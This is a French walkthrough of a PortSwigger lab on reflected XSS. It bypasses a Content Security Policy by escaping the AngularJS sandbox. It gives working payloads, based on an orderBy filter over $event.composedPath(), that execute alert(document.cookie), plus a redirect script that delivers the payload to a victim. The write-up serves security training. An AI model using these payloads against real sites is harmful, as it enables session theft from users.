---
icon: code
---

# Évasion du sandbox AngularJS avec CSP

### Reflected XSS with AngularJS sandbox escape and CSP

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp" %}

Réaliser une attaque de type cross-site scripting réfléchie qui contourne la Content Security Policy, s’échappe du sandbox AngularJS et exécute `alert(document.cookie)`.

**Observations**\
Le site utilise une politique CSP qui empêche l’exécution de scripts provenant d’un domaine externe :

```javascript
default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
```

<figure><img src="../../.gitbook/assets/image (399).png" alt=""><figcaption></figcaption></figure>

En consultant la cheat-sheet de PortSwigger, on identifie un vecteur AngularJS fonctionnel qui force l’évaluation via un filtre `orderBy` appliqué à l’événement `$event.composedPath()`.

{% embed url="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

<figure><img src="../../.gitbook/assets/image (400).png" alt=""><figcaption></figcaption></figure>

* Pour déclencher une alerte :

```javascript
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(1)'>
```

<figure><img src="../../.gitbook/assets/image (401).png" alt=""><figcaption></figcaption></figure>

* Pour afficher la valeur de `document.cookie` :

```javascript
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

Exemple d’URL construite pour livrer le payload et forcer l’exécution côté victime :

```javascript
<script>
location = 'https://0a7d008d035a764f8087997e004a0051.web-security-academy.net/?search=<input id=x+ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27>#x';
</script>
```

<figure><img src="../../.gitbook/assets/image (403).png" alt=""><figcaption></figcaption></figure>
